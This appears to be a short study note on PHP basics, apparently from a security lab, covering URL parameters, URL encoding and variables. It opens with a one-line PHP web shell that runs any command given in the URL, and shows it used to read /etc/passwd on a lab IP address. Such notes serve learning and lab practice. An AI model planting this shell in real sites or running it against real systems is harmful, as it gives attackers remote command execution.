## Simple PHP Shell
A simple PHP shell can be set up in one line:

`<?php system($_GET['fname']); ?>`

system(): allows you to run commands

$_GET: this parameter allows you to provide a value in the URL of the site you are browsing to

fname: the variable/value you are providing

## How to send parameters through a URL
`192.168.75.134/get.php?fname=cat%20/etc/passwd`

Set values after running the php file. The variable will be set equal to your provided value

_Note: URLs will not work with spaces! You must use URL encoding to get around this._

: : %3A
/ : %2F
[space] : %20

## Using Variables
Define a variable with `$`

Utilize variables by appending them with .$_variable-name_ or utilizing it in quotes "$_variable-name_"

![image](https://user-images.githubusercontent.com/70721251/113240905-a01fbf80-927b-11eb-9d90-f6abfd2150f4.png)

## Tips
1. Use echo!!!! If something isn't working, break it down line by line and use echo to see what can run.

## References
https://www.php.net/manual/en/function.str-rot13.php

https://www.mobilefish.com/services/rot13/rot13.php

https://www.rdocumentation.org/packages/sfsmisc/versions/1.1-8/topics/rotn

https://www.mobilefish.com/services/eval_gzinflate_base64/eval_gzinflate_base64.php
